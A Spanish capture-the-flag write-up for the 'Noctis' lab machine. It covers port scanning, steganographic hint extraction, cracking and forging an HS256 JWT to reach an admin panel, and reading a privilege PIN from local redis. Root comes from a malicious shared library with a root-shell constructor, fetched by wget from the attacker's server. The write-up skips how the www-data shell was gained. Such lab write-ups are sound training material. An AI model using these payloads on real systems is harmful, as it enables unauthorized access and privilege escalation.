# Noctis

**Dificultad:** Media

### Reconocimiento

Empezamos con un escaneo completo de puertos:

```bash
sudo nmap -p- -sS --open --min-rate 1000 -n -vvv -Pn 172.17.0.2 -oG allPorts
```

Resultado:

```
22/tcp open  ssh
80/tcp open  http
```

Enumeramos versiones y scripts:

```bash
sudo nmap -p22,80 -sVC -vvv 172.17.0.2 -oN targeted
```

Hallazgos:

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx
|_http-title: NOCTIS Systems — Orbital Intelligence
```

La web corre sobre **nginx** y muestra una landing corporativa. Lanzamos `whatweb`:

```bash
whatweb -v http://172.17.0.2:80
```

```
Title    : NOCTIS Systems — Orbital Intelligence
Summary  : HTML5, HTTPServer[nginx], nginx, Script
```

La enumeración de directorios con `ffuf` devuelve siempre `200` con tamaño `2747` bytes (página comodín). Filtramos por tamaño:

```bash
ffuf -c -u "http://172.17.0.2/FUZZ" \
  -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt \
  -e .php,.py,.html,.txt,.bak,.zip,.json \
  -fs 2747
```

No obtenemos rutas relevantes. Pasamos a inspeccionar el código fuente de la página principal.

#### Análisis del código fuente

En el HTML de `http://172.17.0.2/` encontramos un comentario revelador:

```html
<!--
  ============================================================
  bundle: noctis-relic-4.7.x
  nota integración: el arte heredado de esta landing queda sellado en
  /static/img/hero.jpg; el digest se verifica con la clave del turno
  nocturno  ("midnight"). el vhost del panel legacy no se publica en
  los DNS internos por decisión del SOC — se firma por aparte.
  ============================================================
-->
```

Pistas extraídas:

* Imagen con contenido oculto: `/static/img/hero.jpg`.
* Posible contraseña de esteganografía: `midnight`.
* Existe un **vhost de un panel legacy** no publicado en DNS.

### Explotación

#### Extracción con steghide

Descargamos la imagen y comprobamos su tipo:

```bash
wget http://172.17.0.2/static/img/hero.jpg
file hero.jpg
```

```
hero.jpg: JPEG image data, JFIF standard 1.01
```

Extraemos el contenido oculto con `steghide` usando la contraseña `midnight`:

```bash
steghide extract -sf hero.jpg -p midnight
```

```
wrote extracted data to "hint.txt".
```

Contenido:

```bash
cat hint.txt
```

```
side-channel legacy activo
vhost de ops: admin.noctis
stack auth del panel: JWT HS256 (LEGADO)
la clave de firma se rota... o se cracks.
```

Nuevas pistas:

* Vhost del panel: `admin.noctis`.
* Autenticación basada en **JWT HS256** (legado).
* La clave de firma es crackeable.

#### Acceso al panel legacy

Añadimos el vhost a `/etc/hosts`:

```bash
sudo nano /etc/hosts
```

```
172.17.0.2 admin.noctis
```

Accedemos al panel:

```bash
curl -s -i http://admin.noctis/admin/login
```

Es una pantalla de login. Probamos cualquier credencial y el servidor responde emitiendo un JWT de invitado:

```
[+] verification queue engaged.
[+] legacy scope token issued:

eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiZ3Vlc3QiLCJ0aWVyIjoibGVnYWN5Iiwibm90ZSI6Im9wZXJhdG9yIGNsZWFyYW5jZSBwZW5kaW5nIGF1ZGl0IGFwcHJvdmFsIn0.nrK8iqym3wi1P5pXJKjHnWk1Lei-PFo4Vf_-Gn5jW6s

[*] tier: guest — el SOC debe re-firmar para tier admin.
```

Aunque el login "falla", **el servidor emite un JWT de invitado** firmado con HS256. Decodificamos el payload:

```bash
echo 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiZ3Vlc3QiLCJ0aWVyIjoibGVnYWN5Iiwibm90ZSI6Im9wZXJhdG9yIGNsZWFyYW5jZSBwZW5kaW5nIGF1ZGl0IGFwcHJvdmFsIn0.nrK8iqym3wi1P5pXJKjHnWk1Lei-PFo4Vf_-Gn5jW6s' \
  | cut -d. -f2 \
  | base64 -d 2>/dev/null
```

```json
{"user":"admin","role":"guest","tier":"legacy","note":"operator clearance pending audit approval"}
```

El token tiene `role: guest` y `tier: legacy`. El mensaje dice que el SOC debe re-firmar para tier admin. Como la clave HS256 es débil, la crackeamos y forjamos nuestro propio token.

#### Crackeo del secreto HS256

Guardamos el token y lo crackeamos con `hashcat` (modo 16500):

```bash
echo 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiZ3Vlc3QiLCJ0aWVyIjoibGVnYWN5Iiwibm90ZSI6Im9wZXJhdG9yIGNsZWFyYW5jZSBwZW5kaW5nIGF1ZGl0IGFwcHJvdmFsIn0.nrK8iqym3wi1P5pXJKjHnWk1Lei-PFo4Vf_-Gn5jW6s' > jwt.txt

hashcat -m 16500 jwt.txt top12000.txt
```

Resultado:

```
...n5jW6s:midnight
Status...........: Cracked
```

El secreto de firma es **`midnight`**, la misma contraseña del steghide. Coincide con la pista del HTML (`clave del turno nocturno ("midnight")`).

#### Forjado del token de admin

Con el secreto en mano, creamos un token nuevo con `role: admin` y `tier: admin` usando `PyJWT`:

```python
import jwt, time

secret = "midnight"

payload = {"user":"admin","role":"admin","tier":"admin","note":"operator clearance pending audit approval"}

token = jwt.encode(payload, secret, algorithm="HS256")
print(token)
```

Token forjado obtenido:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYWRtaW4iLCJ0aWVyIjoiYWRtaW4iLCJub3RlIjoib3BlcmF0b3IgY2xlYXJhbmNlIHBlbmRpbmcgYXVkaXQgYXBwcm92YWwifQ.xHJMjaZ3ecoGno3X9GIlHFrXu6CuTVn3dtl_3ffe_Xo
```

#### Uso del token contra el panel

Inspeccionando las cookies del panel con DevTools (`F12` → **Application** → **Cookies** → `http://admin.noctis`) vemos que la cookie de sesión se llama **`noctauth`**. Sustituimos su valor por el token forjado:

```js
document.cookie = "noctauth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjoiYWRtaW4iLCJyb2xlIjoiYWRtaW4iLCJ0aWVyIjoiYWRtaW4iLCJub3RlIjoib3BlcmF0b3IgY2xlYXJhbmNlIHBlbmRpbmcgYXVkaXQgYXBwcm92YWwifQ.xHJMjaZ3ecoGno3X9GIlHFrXu6CuTVn3dtl_3ffe_Xo; path=/";
```

Con el token de admin en la cookie `noctauth` accedemos al panel de administración.

### Escalada de privilegios

#### Enumeración inicial

Como `www-data` empezamos enumerando vectores típicos de escalada: procesos, capabilities y usuarios con home:

```bash
ps aux
getcap -r / 2>/dev/null
cat /etc/passwd | grep "/home"
```

Del listado de procesos destacan dos cosas:

```
redis         20  ... redis-server 127.0.0.1:6379
www-data     140  ... python3 /opt/web/admin.py
www-data     141  ... python3 /opt/web/main.py
```

Y de las capabilities:

```
/usr/bin/noctgate cap_setgid,cap_setuid=ep
```

Dos elementos llaman la atención:

* **`/usr/bin/noctgate`** con `cap_setgid,cap_setuid=ep`. Es un binario al que se le han concedido capabilities para cambiar de UID/GID, es decir, está pensado para "saltar" a otro usuario. Es el primer vector a investigar.
* Un **redis local** escuchando en `127.0.0.1:6379` que, por el contexto de la máquina (vimos `admin.py` y `main.py`), podría contener secretos.

#### Análisis de `noctgate`

Ejecutamos el binario sin argumentos para ver qué hace:

```bash
/usr/bin/noctgate
```

```
╭──────────────────────────────────────────╮
│   NIGHT GATE v1.3 · NOCTIS SYSTEMS 0x2A  │
│   canal operator → contexto NOC (nova)   │
╰──────────────────────────────────────────╯

[noctgate] montando canal seguro...
[noctgate] PIN de ciclo actual: 1234
[noctgate] PIN rechazado.
[noctgate] pista SOC: el pin rota por ciclo — el actual reside en el VAULT (redis-local), no aqui.
```

El binario:

* Pide un **PIN** por `stdin`.
* Si es correcto, salta al contexto de la operadora **`nova`**.
* Si falla, imprime una pista muy concreta: **el PIN rota por ciclo y el actual reside en el VAULT (redis-local)**.

Se descarta el brute force y el reversing puro: la solución es **leer el PIN de redis y pasárselo al binario**.

Para confirmar el comportamiento, revisamos las cadenas del binario:

```bash
strings -a /usr/bin/noctgate | grep -Ei 'pin|nova|vault|redis|gate|exec'
```

Aparecen referencias a `setresuid`, `setresgid`, `chdir /home/nova`, `execl`, `bash`, `nova@noctis` y el mensaje del VAULT. Todo encaja: el binario hace `setresuid`/`setresgid` a `nova`, monta el entorno y lanza una shell. La única pieza que falta es el PIN correcto.

#### Consulta a redis

Sabiendo que el PIN está en redis y que redis escucha en `127.0.0.1:6379`, lo consultamos directamente desde la propia shell (no hace falta forwarding: estamos en la misma máquina que redis):

```bash
redis-cli -h 127.0.0.1 -p 6379 ping
redis-cli -h 127.0.0.1 -p 6379 keys '*'
```

```
PONG
1) "vault:gate:pin:cur"
2) "flag:prod:root:pending"
3) "backup:shadow:2024"
4) "audit:0xF1:journal"
5) "fleet:vnt-771"
6) "vault:creds:nova:main"
7) "vault:note:ops"
8) "fleet:vnt-014"
```

La primera clave, `vault:gate:pin:cur`, es exactamente lo que busca `noctgate`. Leemos su valor:

```bash
redis-cli -h 127.0.0.1 -p 6379 get vault:gate:pin:cur
```

```
"noct-7714-void"
```

#### www-data → nova

Introducimos el PIN en `noctgate`:

```bash
/usr/bin/noctgate
# PIN: noct-7714-void
```

```
[noctgate] PIN aceptado. puenteando a contexto de operadora NOC...
nova@noctis:~$
```

Ya somos `nova`:

```bash
id
# uid=1001(nova) gid=1001(nova) groups=1001(nova)
```

> La clave `vault:creds:nova:main` (`n0v4-xr-7734`) es la contraseña de `nova` para `su`/SSH, pero no fue necesaria al usar el PIN.

#### nova → root (library hijacking sobre `voidaudit`)

Enumeramos binarios SUID:

```bash
find / -type f -perm -4000 2>/dev/null
```

```
...
/usr/bin/voidaudit
```

`voidaudit` es SUID root:

```bash
ls -l /usr/bin/voidaudit
```

```
-rwsr-xr-x 1 root root 16424 Oct 13 16:31 /usr/bin/voidaudit
```

Al ejecutarlo, carga una librería custom:

```bash
ldd /usr/bin/voidaudit
```

```
libnoctsec.so => /opt/noctis/lib/libnoctsec.so (0x...)
```

Comprobamos los permisos del directorio y de la librería:

```bash
ls -l /opt/noctis/lib/
```

```
-rw-r--r-- 1 nova nova 15648 Oct 13 16:31 libnoctsec.so
```

La librería pertenece a `nova`, así que **podemos sobrescribirla**. Cuando `voidaudit` (SUID root) se ejecute, cargará nuestra versión maliciosa y la ejecutará **como root**. El propio binario lo insinúa al ejecutarse:

```
[0xF8] shim re-firmado (no recompilado) por nova (delegación de parcheo)
```

Creamos una librería maliciosa. La función de constructor (`__attribute__((constructor))`) se ejecuta al cargar la librería, antes de `main`, con los privilegios del binario (root):

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
static void pwn(void) {
    setuid(0);
    setgid(0);
    setenv("PATH", "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", 1);
    system("/bin/bash -p");
}

void noctsec_boot(void) {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
```

Compilamos como shared library:

```bash
gcc -shared -fPIC -o libnoctsec.so evil.c
```

En nuestra máquina atacante servimos la librería:

```bash
python3 -m http.server 8000
```

Desde la shell de `nova`:

```bash
cd /opt/noctis/lib/
wget http://172.17.0.1:8000/libnoctsec.so
mv libnoctsec.so libnoctsec.so.bak   # backup del original
mv libnoctsec.so.1 libnoctsec.so
```

Ejecutamos el SUID:

```bash
/usr/bin/voidaudit
```

```
root@noctis:/opt/noctis/lib# whoami
root
```

¡Somos **root**!
